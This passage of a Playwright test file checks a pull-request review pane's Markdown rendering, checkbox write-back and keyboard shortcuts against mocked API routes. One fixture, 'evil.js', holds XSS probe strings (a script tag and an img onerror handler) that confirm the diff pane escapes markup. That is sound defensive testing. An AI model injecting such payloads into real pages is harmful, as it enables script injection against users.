// The pull request pane in a real browser, as a test rather than a driver.
//
// The real page from the real server, started in-process the way api.test.js
// does. What the page asks the server for is answered by the browser instead:
// Playwright fulfils the API routes with a fixture and mocks the /pty socket, so
// the server only ever serves static files. No gh, no git, no claude, no PTY,
// no port to pin and nothing left running -- and no harness either. The path
// exercised is app.js -> renderPrTab -> description -> taskRow -> writeThrough,
// which is the pane, and it is the part test/pr.test.js cannot reach: it runs
// pr.js in Node with no DOM, and everything from parsed blocks to elements is
// unexported.
//
// What it asserts is what has shipped broken here believing the CSS (#6,
// docs/Verifying.md): raw markup showing as text, headings not rendering as
// headings, checkboxes that did not write back.
//
// The one thing it cannot see: the status fixture below is shaped by hand from
// what /api/status answers today. A field the server renames and the client
// follows would still pass here. A stub gh (#54) is what puts the server's own
// shaping in front of this test; until then, groups and checks
// at least come from the server's shapers.
//
// Two things about the shape of this file, both of which have cost a debugging
// session. The tests below share one page, so a tick in one is still ticked in
// the next -- assert a count against what the page shows rather than against a
// number written here, or the test that changes it breaks the test that reads
// it. And every `route` mock is this repo's own copy of a route's contract: the
// server can change its answer and nothing here will fail, because no test
// calls the real handler. When a route's response shape changes, the mock is
// not optional follow-up -- it is part of that change, and a merge that carries
// this file to a branch whose routes have moved on will pass its own diff and
// blank the pane at runtime. That happened merging into queue-tabs on
// 2026-09-19, where /api/pr/task answers with the new body and the old mock's
// `{queue: null}` assigned undefined over it.
//
// One suite, run once per engine and in two halves: chromium-1.test.js,
// chromium-2.test.js and the same for firefox beside this file each set
// PRCODER_TEST_BROWSER and PRCODER_TEST_HALF and import it, and `node --test`
// runs each in a process of its own, so the halves run side by side. Not
// itself a .test.js, so the glob in `npm test` never runs it bare. Both engines, because a test written against one engine's
// layout has been wrong in the other. Skipped rather than failed when
// Playwright or the engine is missing: `npm test` on a machine without either
// stays green with a note, and CI, which installs both, is where this is
// enforced.
import { test as nodeTest, before, after } from 'node:test';
import assert from 'node:assert/strict';
import { existsSync, readFileSync } from 'node:fs';
import { server } from '../../server.js';
import { bucket } from '../../files.js';
import { rollup } from '../../github.js';
import { firefoxEnv, pinPlatform } from '../../tools/driver.mjs';
import { QUIT_CODE } from '../../public/ui.js';
import { HINT_MS } from '../../public/keys.js';
import { REF_STATES_MOST } from '../../public/items.js';

// If a socket ever gets past the mock, the in-process server spawns this (read
// at connect time) rather than a real `claude` in this repo -- which is what the
// first draft of the exit bar's test did, over a glob that missed a query
// string (2026-09-23).
process.env.PRCODER_AGENT_BIN = '/usr/bin/false';

const engineName = process.env.PRCODER_TEST_BROWSER;
let engine;
try { engine = (await import('playwright'))[engineName]; } catch { /* not installed */ }
const skip = !engine ? 'playwright is not installed (npm ci without --omit=dev)'
  : !existsSync(engine.executablePath()) ? `${engineName} is not installed: npx playwright install ${engineName}`
    : false;
// Which half of the file this process registers: '1', '2', or unset for all
// of it. The halves are split by `secondHalf()` below, not by a count, so
// each keeps the file's order. Halves rather than one file per engine because
// the suite runs its tests one after another and Firefox's run was the whole
// of CI's `npm test` (#213).
const half = process.env.PRCODER_TEST_HALF;
// Anything else would match neither half, and the file would pass with no
// tests in it.
if (half !== undefined && half !== '1' && half !== '2') {
  throw new Error(`PRCODER_TEST_HALF is ${JSON.stringify(half)}: it has to be '1', '2' or unset`);
}
let inHalf = '1';
/** Starts the second half: every test after this call is the second process's. */
const secondHalf = () => { inHalf = '2'; };
// Each run's names carry its engine, so a CI log says which one broke.
const test = (name, ...rest) => (!half || half === inHalf) && nodeTest(`${name} [${engineName}]`, ...rest);

// Each line here is a regression: `_for_` showed its underscores, `~struck~`
// its tildes, HTML comments showed as text, `##` rendered literally, and a
// <details> left a stray `</details>` behind. The quote is here because neither
// of this repo's own descriptions has one, so no driver run ever showed it. The
// tasks are in the lead, above the first `##`, because sections render folded
// and a click needs a visible box.
const BODY = [
  'Prose with _for_ in it, ~struck~ out, and a mention of #7.',
  '',
  '> A quoted line',
  '> that continues.',
  '',
  '<!-- a comment',
  'spanning two lines -->',
  '',
  '- [ ] first task',
  '- [x] second task',
  '',
  '## Notes on the change',
  '',
  '### A sub-heading',
  '',
  '<details><summary>Folded notes</summary>',
  '',
  'Inside the fold.',
  '',
  '</details>',
  '',
  '## Before merging',
  '',
  '<!-- begin checklist -->',
  '- [ ] a task between comments',
  '<!-- end checklist -->',
].join('\n');

// A long slug on purpose: the head's repository line is built to be clipped,
// and `example/repo` fits any pane this ever opens at. This one is real.
const REPO = 'https://github.com/heal-data-stewards/heal-vlmd-AI-pipeline';
// One added file, with markup in it: the diff pane highlights a NEW file from
// Prism's tokens, and this is the source that shows if any of it is ever built
// as HTML rather than text.
const SOURCE = 'const s = "<script>alert(1)</script>"; // <img src=x onerror=alert(2)>\n\nf(1)';
// The one extension whose grammar is not built on core alone: prism-tsx needs
// the jsx and typescript grammars under it, and without them the markup below
// tokenizes as operators and bare text rather than tags and attributes.
const TSX = 'const B = ({ n }: { n: number }) => <div className="b">{n}</div>;';
// One line far wider than any pane, in a file no grammar claims, so the Wrap
// test is about layout alone. Not in `added`: several tests read the Files
// count as 2, so the page that wants it asks for it (`withLong` below).
const LONG = 'A line that goes on ' + 'and on '.repeat(80) + 'to the end.\nShort.';
const added = { 'evil.js': SOURCE, 'app.tsx': TSX };
const sources = { ...added, 'long.txt': LONG };
const fileRow = (p, i) => ({
  path: p, group: bucket(p), additions: sources[p].split('\n').length, deletions: 0, viewed: false,
  url: `${REPO}/pull/12/files#diff-${i}`, blob: `${REPO}/blob/aaaa/${p}`,
  blame: `${REPO}/blame/aaaa/${p}`, history: `${REPO}/commits/aaaa/${p}`,
});
const files = Object.keys(added).map(fileRow);
const pr = {
  number: 12, title: 'A fixture pull request', body: BODY, url: `${REPO}/pull/12`,
  state: 'OPEN', isDraft: false, headRefName: 'topic', baseRefName: 'main',
  additions: 1, deletions: 0, changedFiles: files.length, files,
  headRefOid: 'a'.repeat(40), updatedAt: '2026-09-19T00:00:00Z', isCrossRepository: false,
  headRepo: 'heal-data-stewards/heal-vlmd-AI-pipeline', headOwner: 'heal-data-stewards',
  reviewDecision: '', nodeId: 'PR_fixture',
  checks: rollup([]), counts: { comments: 0, reviews: 0 },
  issues: [{ number: 7, url: `${REPO}/issues/7`, closes: false, title: 'Per-route locking' }],
};
const status = {
  branch: 'topic', head: 'b'.repeat(40), detached: false, dirtyFiles: [], sync: 'synced', ahead: 0,
  defaultBranch: 'main', nameWithOwner: 'heal-data-stewards/heal-vlmd-AI-pipeline',
  mirrorFailed: false,
  // Where the branch's pull request was looked for, and what was found: the
  // one repository, with the fixture PR in it (branchPrs in github.js).
  repos: ['heal-data-stewards/heal-vlmd-AI-pipeline'], remotes: { 'heal-data-stewards/heal-vlmd-AI-pipeline': 'origin' },
  branchPrs: [{ number: 12, title: pr.title, url: pr.url, state: 'OPEN', isDraft: false, headRefName: 'topic', baseRefName: 'main',
    repo: 'heal-data-stewards/heal-vlmd-AI-pipeline', headRepo: 'heal-data-stewards/heal-vlmd-AI-pipeline', headOwner: 'heal-data-stewards', isCrossRepository: false }],
  pr, queue: [],
};
/** The status with `long.txt` as a third added file, for a page about long lines. */
const withLong = (st) => ({ ...st, pr: { ...st.pr, files: [...files, fileRow('long.txt', files.length)] } });

/** What /api/prs answers: the open pull requests, and the repository they are in. */
const prsAnswer = (prs, repo = status.nameWithOwner) => ({ repo, prs });
// What /api/issues answers for a repository with nothing: the Issues tab is
// always there, so every page gets this unless a test routes its own.
const EMPTY_ISSUES = { milestones: [], issues: [], total: 0, listed: 0, repo: 'heal-data-stewards/heal-vlmd-AI-pipeline', mentions: [] };
// What /api/milestones answers: the repository's open ones, in GitHub's order,
// which the picker ranks. One carries its counts, which the milestone line's
// pie is drawn from: 5 of 11 done.
const FOUR_COUNTS = { pulls: { open: 4, merged: 2, closed: 1 }, issues: { open: 2, closed: 3 } };
const MILESTONES = { repo: 'heal-data-stewards/heal-vlmd-AI-pipeline', milestones: [
  { number: 3, title: 'Not urgent', dueOn: null }, { number: 4, title: 'Needed soon', dueOn: null, counts: FOUR_COUNTS },
  { number: 1, title: 'v1.0', dueOn: '2026-11-01T00:00:00Z' }] };
// What /api/milestone answers, for the milestone viewer: what is open on one
// milestone, as milestoneItems in github.js has it. Needed soon holds the
// fixture pull request and three more, labelled every way the viewer reads --
// a priority and an effort, neither, and an effort written the old way -- and
// two issues, one of them with a pull request under way; what is on no
// milestone is one of each, unjudged; any other milestone is empty.
const viewPull = (number, title, labels, extra = {}) => ({
  number, title, url: `${REPO}/pull/${number}`, isDraft: false, isCrossRepository: false, headRefName: `branch-${number}`, baseRefName: 'main',
  createdAt: '2026-09-01T00:00:00Z', updatedAt: '2026-09-10T00:00:00Z', author: 'gaurav', additions: 100, deletions: 50, changedFiles: 3, lines: 150,
  viewed: null, merge: 'ready', reviewDecision: null, milestone: null, labels, lead: '', body: '', closes: [], ...extra });
const viewIssue = (number, title, labels, pulls = []) => ({
  number, title, url: `${REPO}/issues/${number}`, createdAt: '2026-09-01T00:00:00Z', updatedAt: '2026-09-05T00:00:00Z', labels, pulls });
const viewOf = (number) => {
  const m = MILESTONES.milestones.find((x) => x.number === number);
  const [pulls, issues] = number === 4 ? [[
    viewPull(12, 'A fixture pull request', ['Priority: High', 'Effort: S']),
    viewPull(30, 'The largest one', ['Priority: High', 'Effort: XL'], { merge: 'conflicts' }),
    viewPull(31, 'Nobody has judged this', ['bug']),
    viewPull(32, 'Sized the old way', ['Size: M'], { reviewDecision: 'APPROVED' }),
  ], [
    viewIssue(40, 'Drop everything for this', ['Priority: Urgent']),
    viewIssue(41, 'An issue with a pull request under way', [], [{ number: 31, url: `${REPO}/pull/31`, isDraft: true }]),
  ]] : number == null ? [[viewPull(50, 'On no milestone', [])], [viewIssue(51, 'An untriaged issue', [])]] : [[], []];
  return {
    repo: MILESTONES.repo, number, read: Date.now(), pulls, issues, total: pulls.length + issues.length, listed: pulls.length + issues.length,
    milestone: number == null ? null : { number, title: m?.title ?? `#${number}`, dueOn: m?.dueOn ?? null,
      description: number === 4 ? 'Before other people use it.' : '', closed: !m, counts: m?.counts ?? null },
  };
};
// And /api/pulls, which the page asks for the last listing as it opens, for
// the PRs tab's count, and the tab asks for a fresh one on a visit. `age` is
// how long before the request it was read, in ms: a day, so it says nothing
// about a tag that anything else has.
const EMPTY_PULLS = { milestones: [], pulls: [], total: 0, listed: 0, age: 86_400_000 };

let browser;
let page;
const posted = [];

/**
 * Runs in the page: `window.statesOut` is how many reads of the tags' states
 * it has sent and not yet taken the answer to. The count falls in the same
 * turn as the page's own handling of the answer, so anything that then looks
 * from outside sees both or neither (asksAre).
 */
function countStatesReads() {
  const real = window.fetch;
  window.statesOut = 0;
  window.fetch = async (...args) => {
    if (!String(args[0]).endsWith('/api/queue/states')) return real.apply(window, args);
    const landed = () => { window.statesOut -= 1; };
    window.statesOut += 1;
    const res = await real.apply(window, args).catch((e) => { landed(); throw e; });
    const json = res.json.bind(res);
    res.json = () => json().finally(landed);
    return res;
  };
}

// A page with every route answered, so a test that needs a module map of its
// own -- Prism loads once per page -- can open a second one. `prs` is the
// switcher's list, empty unless a test is about it, and null for a fetch that
// fails; `st` and `ready` are for a page with no pull request, which has no
// title to wait on. `below` is git's answer for a branch with no PR, and none
// unless a test is about it, since the real one would ask this clone's git.
// `pty` is the mock socket's handler, for a test that needs the agent to do
// something. A regex, not `**/pty`: a glob has to match the whole URL, so the
// exit bar's `/pty?model=...` slipped past it to the real server. `pageSocket`
// is the handler for the page's own socket (`/page`), which carries nothing
// but a quit's close: mocked and left open unless a test is about it. `whoami` is
// the model and effort prcoder's command line started the agent with, which
// the exit bar is filled with -- or a function given the route, for a test
// that answers it late. `folds` serves index.html with that list in place of
// its `data-folds`, which is how a pane's fold is switched on, and `init` runs
// in the page before its own scripts, for a stub of a browser API. `clock`
// installs Playwright's, for a test that moves time on with `p.clock`: `true`
// starts it now, and a time in ms starts it then.
// `history` is /api/history's answer for a page with the History column -- or
// a function answering the route, for a test that counts the reads -- and
// null for one without: whoami then says there is none to read, so no column
// is drawn, which is what every other test here expects of a first open.
// `platform` is the navigator.platform the page reads, and it is Linux unless
// a test is about a Mac, so a run on a Mac does what CI's does. Two things
// hang on it. xterm on a Mac leaves Alt+key to the browser, which under
// Playwright types nothing, so a test could not tell a key the agent got from
// one it lost; on Linux it sends ESC m for Alt+M on the keydown. And
// Playwright's Alt+key arrives as the key's own character, `m` or `]`, and
// on a Mac `]` is Option typing an ASCII symbol, which bindKeys leaves to the
// agent (pinPlatform in tools/driver.mjs).
async function newPage({ prs = [], st = status, ready = '#pr-head .pr-title', below = null, pty = () => {}, pageSocket = () => {},
  whoami = { model: '', effort: '' }, folds = null, init = null, clock = false, history = null, worktrees = [], platform = 'Linux x86_64' } = {}) {
  const p = await browser.newPage();
  await p.addInitScript(pinPlatform, platform);
  await p.addInitScript(countStatesReads);
  if (init) await p.addInitScript(init);
  if (clock) await p.clock.install(clock === true ? undefined : { time: clock });
  if (folds) {
    await p.route((u) => u.pathname === '/', async (r) => {
      const res = await r.fetch();
      const html = await res.text();
      const body = html.replace('data-folds="diff term"', `data-folds="${folds}"`);
      assert.notEqual(body, html, 'the switch is where index.html says');
      return r.fulfill({ response: res, body });
    });
  }
  await p.routeWebSocket(/\/pty(\?|$)/, pty);
  await p.routeWebSocket(/\/page$/, pageSocket);
  await p.route('**/api/whoami', (r) => (typeof whoami === 'function'
    ? whoami(r) : r.fulfill({ json: { started: whoami, version: '0.0.0-test', history: !!history } })));
  await p.route('**/api/history', (r) => (typeof history === 'function'
    ? history(r) : r.fulfill({ json: history ? { enabled: true, ...history } : { enabled: false } })));
  await p.route('**/api/status', (r) => r.fulfill({ json: st }));
  await p.route('**/api/prs', (r) => (prs ? r.fulfill({ json: prsAnswer(prs) }) : r.abort()));
  // Mocked like the rest, and empty unless a test gives some: the real route
  // would list this clone's own worktrees, and a driver's `data/wt-<n>` left
  // from a run would put a worktree line in every head here.
  await p.route('**/api/worktrees', (r) => r.fulfill({ json: worktrees }));
  await p.route('**/api/below', (r) => {
    p.belowAsked = r.request().postDataJSON();
    return below ? r.fulfill({ json: below }) : r.abort();
  });
  await p.route('**/api/queue', (r) => r.fulfill({ json: [] }));
  // The states on the queue's tags. `**/api/queue` above does not match it,
  // and unmocked it reaches the real route: this clone's own queue file, and
  // real gh for whatever it refers to. Nothing read unless a test sets
  // `p.states`, and of that only the keys asked about, as the route answers;
  // what was asked is kept on the page, as `belowAsked` is.
  await p.route('**/api/queue/states', (r) => {
    const asked = r.request().postDataJSON();
    (p.statesAsks ??= []).push(asked);
    const { states = {}, ...rest } = p.states ?? { age: 0, unchecked: null };
    return r.fulfill({ json: { ...rest, states: Object.fromEntries(Object.entries(states).filter(([k]) => asked.keys?.includes(k))) } });
  });
  await p.route('**/api/issues', (r) => r.fulfill({ json: EMPTY_ISSUES }));
  await p.route('**/api/milestones', (r) => r.fulfill({ json: MILESTONES }));
  // The viewer's read of one milestone, with what was asked kept on the page.
  await p.route('**/api/milestone', (r) => {
    const asked = r.request().postDataJSON();
    (p.milestoneAsks ??= []).push(asked);
    return r.fulfill({ json: viewOf(asked.number) });
  });
  // Answers with the milestone picked, as GitHub would have it, and keeps
  // what was asked on the page for a test to read.
  await p.route('**/api/pr/milestone', (r) => {
    const asked = r.request().postDataJSON();
    (p.milestonePicks ??= []).push(asked);
    return r.fulfill({ json: { milestone: MILESTONES.milestones.find((m) => m.number === asked.number) ?? null } });
  });
  await p.route('**/api/pulls', (r) => r.fulfill({ json: EMPTY_PULLS }));
  await p.route('**/api/pr/viewed', (r) => r.fulfill({ json: { ok: true } }));
  await p.route('**/api/diff', (r) => {
    const { path } = r.request().postDataJSON();
    const lines = sources[path].split('\n');
    return r.fulfill({ json: {
      path, patch: `@@ -0,0 +1,${lines.length} @@\n` + lines.map((l) => '+' + l).join('\n'),
    } });
  });
  // The route answers with the body GitHub now holds, and the client paints
  // both sets of checkboxes from it -- so a mock that returns anything else
  // blanks the description on the first tick, and every later assertion about
  // this page is against an empty pane.
  await p.route('**/api/pr/task', (r) => {
    const task = r.request().postDataJSON();
    posted.push(task);
    const box = task.done ? '- [x] ' : '- [ ] ';
    return r.fulfill({ json: { body: BODY.replace(`- [${task.done ? ' ' : 'x'}] ${task.text}`, box + task.text) } });
  });
  await p.goto(`http://127.0.0.1:${server.address().port}/`);
  await p.waitForSelector(ready);
  return p;
}

/** Opens `path` from the Files tab, and waits for the diff pane to show it. */
async function openFile(p, path = 'evil.js') {
  await p.locator('#pr-head .tab', { hasText: 'Files' }).click();
  await p.locator(`.file[data-path="${path}"] .path`).click();
  await p.waitForFunction((path) => document.getElementById('diff-path').textContent === path
    && document.querySelectorAll('#diff-body .dl').length > 0, path);
}

// What before() is doing, for after() to wait on: when the name pattern
// matches no test in this file, `node:test` runs the after hooks without
// waiting for an async before() to finish. after() then found no browser and
// a server not yet listening, closed nothing, and before() went on to start
// both: the process never exited, and printed nothing (#230). Seen in Node
// 26.13 and 26.14; 22 and 24, which package.json's engines also allow, are
// unchecked. The wait can go once nodejs/node#68092 is fixed in every Node
// those engines allow (#239, which has a file that shows whether a Node has
// the bug, and what else to change when the wait goes).
let starting = null;
before(() => (starting = start()));
async function start() {
  if (skip) return;
  await new Promise((res) => server.listen(0, '127.0.0.1', res));
  // The drivers' way round macOS 27 keeping a terminal-launched Firefox out of
  // its own app data (tools/driver.mjs); #80 is when it comes out. The timeout
  // is what bounds after()'s wait on this: a launch that stalls fails before()
  // in a minute, rather than holding both hooks for Playwright's default three.
  browser = await engine.launch({ timeout: 60_000, ...(engineName === 'firefox' ? { env: { ...process.env, ...firefoxEnv() } } : {}) });
  // The shared page is the first half's: a test after secondHalf() that
  // reaches for it fails, saying where it has to go, rather than passing on
  // a page none of the tests before it has touched. Such a test passes in a
  // run of the whole file, so the message is all that points at the split.
  page = half === '2'
    ? new Proxy({}, { get(_, key) { throw new Error(`page.${String(key)}: the shared page is the first half's; move this test above secondHalf(), or open a page of its own with newPage()`); } })
    : await newPage();
}

// Without both, `node --test` never exits. A before() that failed is its own
// test failure, so here it only means closing whatever it got as far as.
after(async () => {
  await starting?.catch(() => {});
  await browser?.close();
  if (server.listening) await new Promise((res) => server.close(res));
});

test('raw markup does not reach the page as text', { skip }, async () => {
  // textContent, not innerText: the folded sections are hidden, and a stray
  // `</details>` inside one is exactly what this is for.
  const text = await page.$eval('#pr-body .md', (el) => el.textContent);
  for (const raw of ['<!--', '-->', '##', '</details>', '<summary>', '_for_', '~', '> ']) {
    assert.ok(!text.includes(raw), `${JSON.stringify(raw)} rendered as text in: ${text}`);
  }
  assert.ok(text.includes('Prose with for in it, struck out'), text);
  assert.equal(await page.locator('#pr-body .md del').textContent(), 'struck');
});

test('a > run is one quote, its lines kept as lines', { skip }, async () => {
  const quotes = page.locator('#pr-body .md blockquote');
  assert.equal(await quotes.count(), 1);
  // innerText, so the <br> the renderer puts between the lines reads as one.
  assert.equal(await quotes.first().evaluate((el) => el.innerText), 'A quoted line\nthat continues.');
});

test('a ## starts a folded section, and deeper headings keep their depth', { skip }, async () => {
  assert.deepEqual(await page.locator('.md-section > summary h3').allTextContents(),
    ['Notes on the change', 'Before merging']);
  assert.equal(await page.locator('.md-section[open]').count(), 0, 'sections open by default');
  // Two levels down from the section heading, so ### is h5 and the <summary>
  // promoted to #### is h6.
  assert.deepEqual(await page.locator('.md-section h5').allTextContents(), ['A sub-heading']);
  assert.deepEqual(await page.locator('.md-section h6').allTextContents(), ['Folded notes']);
});

test('checkboxes render with their state, and a tick posts through', { skip }, async () => {
  const boxes = page.locator('.task input[type=checkbox]');
  assert.equal(await boxes.count(), 3);
  assert.deepEqual(await boxes.evaluateAll((list) => list.map((b) => b.checked)), [false, true, false]);
  assert.equal(await page.locator('.task.done').count(), 1);

  // Named by its line, which the row's <label> used to do for it. The title is
  // the same on every box, so it can't be what tells them apart.
  assert.equal(await page.getByRole('checkbox', { name: 'first task', exact: true }).count(), 1);
  assert.equal(await page.getByRole('checkbox', { name: 'second task', exact: true }).isChecked(), true);

  // The text is for reading and copying: a click on it ticks nothing.
  await page.locator('.task > span').first().click();
  assert.equal(await boxes.first().isChecked(), false);
  assert.deepEqual(posted, []);

  await boxes.first().click();
  await page.waitForFunction(() => document.querySelectorAll('.task.done').length === 2);
  assert.deepEqual(posted, [{ index: 0, done: true, text: 'first task' }]);
  // The count moves with the box, from the body the route answered, rather
  // than a poll up to a minute later.
  assert.ok((await page.locator('#pr-head .tab').allTextContents()).includes('Detail (2/3)'));
});

test('the queue\'s PR #N tab names each box by its line, and its ▶ types the line without ticking it', { skip }, async () => {
  const typed = [];
  const fresh = await newPage({ pty: (ws) => ws.onMessage((m) => {
    const msg = JSON.parse(m);
    if (msg.type === 'input') typed.push(msg.data);
  }) });
  await fresh.locator('#queue-body .tab[data-tab="pr"]').click();
  const box = fresh.locator('#queue-body').getByRole('checkbox', { name: 'first task', exact: true });
  assert.equal(await box.count(), 1);
  assert.equal(await box.isChecked(), false);
  // The row's ways, in every row's order; ▶ types the bare line, unsent, and
  // the box is still GitHub's to tick.
  const row = fresh.locator('#queue-body .item.source').first();
  assert.deepEqual(await row.locator('.actions button').allTextContents(), ['▶', '↓']);
  await row.locator('.actions button').first().click();
  for (let i = 0; !typed.length && i < 100; i++) await new Promise((r) => setTimeout(r, 50));
  assert.deepEqual(typed, ['first task']);
  assert.equal(await box.isChecked(), false);
  await fresh.close();
});

// Alt+[, ] and \ press the queue's Local, PRs and Issues tabs, from the page
// and from the terminal alike, and the agent gets none of them: not ESC [,
// which it would read as the start of a control sequence. The focus stays
// where it was, so the prompt being typed is not left.
test('Alt+[, Alt+] and Alt+\\ switch the queue\'s tab, from the terminal too', { skip }, async () => {
  const { fresh, typed } = await agentPage();
  const on = (name) => fresh.waitForSelector(`#queue-body .tab.on[data-tab="${name}"]`);
  await fresh.locator('#queue-body .tab[data-tab="issues"]').waitFor();
  await fresh.locator('#term-host').click();
  await fresh.keyboard.press('Alt+BracketRight');
  await on('pulls');
  await fresh.keyboard.press('Alt+Backslash');
  await on('issues');
  await fresh.keyboard.press('Alt+BracketLeft');
  await on('local');
  assert.equal(await fresh.evaluate(() => !!document.activeElement?.closest('#term-host')), true, 'focus still in the terminal');
  await settle(fresh);
  assert.deepEqual(typed(), [], 'the agent got none of the three');
  await fresh.locator('#term-host textarea').evaluate((t) => t.blur());
  await fresh.keyboard.press('Alt+Backslash');
  await on('issues');
  await fresh.close();
});

// Holding Alt alone for a moment (HINT_MS), from the terminal as from
// anywhere, puts each key on the control it presses; letting go puts them
// away. A key pressed before the moment is up keeps them from showing at all,
// as a Mac's Option typing or a known shortcut does. Ctrl+Alt is not Alt
// alone: on Windows it is AltGr, typing a character.
test('holding Alt shows each shortcut\'s key on the control it presses', { skip }, async () => {
  const fresh = await newPage();
  await fresh.locator('#queue-body .tab[data-tab="issues"]').waitFor();
  const held = () => fresh.evaluate(() => document.documentElement.classList.contains('alt-held'));
  // The key a control shows, or null: its data-hint while the ::after is
  // drawn. Not the ::after's content, which Firefox reports as the attr()
  // unresolved and Chromium with the backslash escaped. One evaluate, not
  // $eval, since the queue redraws its tabs (test/CLAUDE.md).
  const badge = (sel) => fresh.evaluate((s) => {
    const el = document.querySelector(s);
    return getComputedStyle(el, '::after').content === 'none' ? null : el.dataset.hint;
  }, sel);
  const past = () => fresh.waitForTimeout(HINT_MS + 200);
  // Whether the last release of Alt was taken from the browser, which would
  // otherwise give Firefox on Windows and Linux its menu bar, and the focus.
  await fresh.evaluate(() => window.addEventListener('keyup', (e) => { if (e.key === 'Alt') window.altUpTaken = e.defaultPrevented; }));
  const taken = () => fresh.evaluate(() => window.altUpTaken);
  await fresh.locator('#term-host').click();
  await fresh.keyboard.down('Alt');
  assert.equal(await held(), false, 'not at once');
  await fresh.waitForFunction(() => document.documentElement.classList.contains('alt-held'));
  assert.equal(await badge('#queue-body .tab[data-tab="local"]'), '[');
  assert.equal(await badge('#queue-body .tab[data-tab="pulls"]'), ']');
  assert.equal(await badge('#queue-body .tab[data-tab="issues"]'), '\\');
  assert.equal(await badge('#term-fold'), 'G');
  assert.equal(await badge('#queue-body .tab[data-tab="done"]'), null, 'a tab with no key has no badge');
  // Every badge inside the window, the PR switcher's included: its header is
  // at the window's top, where the badge's usual raise would cut it off.
  const outside = await fresh.evaluate(() => [...document.querySelectorAll('[data-hint]')]
    .filter((el) => el.checkVisibility())
    .filter((el) => {
      const r = el.getBoundingClientRect();
      const after = getComputedStyle(el, '::after');
      return r.top + parseFloat(after.top) < 0 || r.right - parseFloat(after.right) > innerWidth;
    })
    .map((el) => el.dataset.hint));
  assert.deepEqual(outside, [], 'a badge past the window\'s edge');
  // Alt+] redraws the tab strip, and no repeat of Alt comes to redraw the
  // badges: a Mac never repeats Option, and elsewhere the repeat moves to ].
  await fresh.keyboard.press('BracketRight');
  await fresh.waitForSelector('#queue-body .tab.on[data-tab="pulls"]');
  assert.equal(await held(), true, 'still held through Alt+]');
  assert.equal(await badge('#queue-body .tab[data-tab="local"]'), '[', 'a tab the redraw replaced keeps its badge');
  assert.equal(await badge('#queue-body .tab[data-tab="issues"]'), '\\');
  await fresh.keyboard.press('BracketLeft');
  await fresh.waitForSelector('#queue-body .tab.on[data-tab="local"]');
  await fresh.keyboard.up('Alt');
  assert.equal(await held(), false);
  assert.equal(await taken(), true, 'a release after the badges is not the menu bar\'s');
  assert.equal(await badge('#queue-body .tab[data-tab="local"]'), null);
  await fresh.keyboard.press('Alt');
  assert.equal(await taken(), false, 'a quick tap of Alt is left to the browser');
  await fresh.keyboard.down('Alt');
  await fresh.keyboard.press('BracketRight');
  await past();
  assert.equal(await held(), false, 'a key inside the moment: no badges');
  await fresh.keyboard.up('Alt');
  await fresh.keyboard.down('Control');
  await fresh.keyboard.down('Alt');
  await past();
  assert.equal(await held(), false, 'Ctrl+Alt is AltGr on Windows');
  await fresh.keyboard.up('Alt');
  await fresh.keyboard.up('Control');
  await fresh.close();
});

// The same tab key twice in quick succession folds the diff and the coding
// agent pane, the one way to fold both, so the queue has the column. One
// press folds nothing, two different keys fold nothing, and the second press
// does not click the tab again, which would reload it.
//
// The double press is Alt+\, a key not pressed before it, with the page's
// clock held still across the two presses. Each press is a round trip to the
// page, and two of them on a loaded CI runner can take longer than AGAIN_MS,
// which would make the second press a first one. Alt+[ again would race the
// other way: on a fast machine it lands within AGAIN_MS of the Alt+[ before
// it, and one press folds.
test('a queue tab\'s key pressed twice folds the diff and the coding agent pane', { skip }, async () => {
  const { fresh, typed } = await agentPage();
  const off = () => fresh.$eval('main', (m) => ['diff', 'term', 'queue'].filter((p) => m.classList.contains(`${p}-off`)));
  await fresh.locator('#pr-head .tab', { hasText: 'Files' }).click();
  await fresh.locator('.file[data-path="app.tsx"] .path').click();
  await fresh.waitForSelector('#diff-body .dl');
  await fresh.evaluate(() => {
    window.tabClicks = 0;
    document.querySelector('#queue-body').addEventListener('click', (e) => { if (e.target.closest('.tab')) window.tabClicks++; }, true);
  });
  await fresh.locator('#term-host').click();
  await fresh.keyboard.press('Alt+BracketRight');
  await fresh.keyboard.press('Alt+BracketLeft');
  await fresh.waitForSelector('#queue-body .tab.on[data-tab="local"]');
  assert.deepEqual(await off(), [], 'two different keys are two switches');
  assert.equal(await fresh.evaluate(() => window.tabClicks), 2);
  await fresh.evaluate(() => {
    const now = performance.now();
    performance.now = () => now;   // an own property, over Performance.prototype's
  });
  await fresh.keyboard.press('Alt+Backslash');
  await fresh.keyboard.press('Alt+Backslash');
  await fresh.evaluate(() => { delete performance.now; });
  await fresh.waitForFunction(() => ['diff-off', 'term-off'].every((c) => document.querySelector('main').classList.contains(c)));
  assert.deepEqual(await off(), ['diff', 'term']);
  await fresh.waitForSelector('#queue-body .tab.on[data-tab="issues"]');
  assert.equal(await fresh.evaluate(() => window.tabClicks), 3, 'the second press does not reload the tab');
  assert.equal(await fresh.evaluate(() => document.activeElement?.id), 'term-fold', 'the focus is on the ▼ that brings the terminal back');
  await settle(fresh);
  assert.deepEqual(await off(), ['diff', 'term'], 'and nothing unfolds either one');
  assert.deepEqual(typed(), [], 'the agent got none of it');
  await fresh.keyboard.press('Alt+KeyG');
  await fresh.waitForFunction(() => !document.querySelector('main').classList.contains('term-off'));
  await fresh.close();
});

// A navigator.keyboard whose layout map says what each key types without
// Option, as Chromium's does, for a test to choose the layout. bindKeys reads
// it before the first press.
const layoutMap = (keys) => `Object.defineProperty(Navigator.prototype, 'keyboard', { configurable: true,
  get: () => ({ getLayoutMap: async () => new Map(${JSON.stringify(Object.entries(keys))}) }) });`;

// On a Mac whose layout types [ and ] with Option, as an Italian or Spanish
// one does, the terminal keeps them: Alt+] there is a bracket for the prompt,
// not a tab switch. Playwright's Alt+] arrives as `]`, which is that press
// on a page that reads a Mac's platform, and the key right of P types + alone
// on an Italian Mac. From anywhere else on the page it still switches the tab.
test('Alt+] that types ] on a Mac goes to the agent, and switches the tab only outside the terminal', { skip }, async () => {
  const fresh = await newPage({ platform: 'MacIntel', init: layoutMap({ BracketRight: '+' }) });
  const tab = () => fresh.locator('#queue-body .tab.on').getAttribute('data-tab');
  await fresh.locator('#queue-body .tab[data-tab="issues"]').waitFor();
  const before = await tab();
  assert.notEqual(before, 'pulls');
  await fresh.locator('#term-host').click();
  await fresh.keyboard.press('Alt+BracketRight');
  await settle(fresh);
  assert.equal(await tab(), before, 'the terminal kept the key');
  await fresh.locator('#term-host textarea').evaluate((t) => t.blur());
  await fresh.keyboard.press('Alt+BracketRight');
  await fresh.waitForSelector('#queue-body .tab.on[data-tab="pulls"]');
  // A letter is still the shortcut's: Alt+G arrives as `g`, which a Serbian
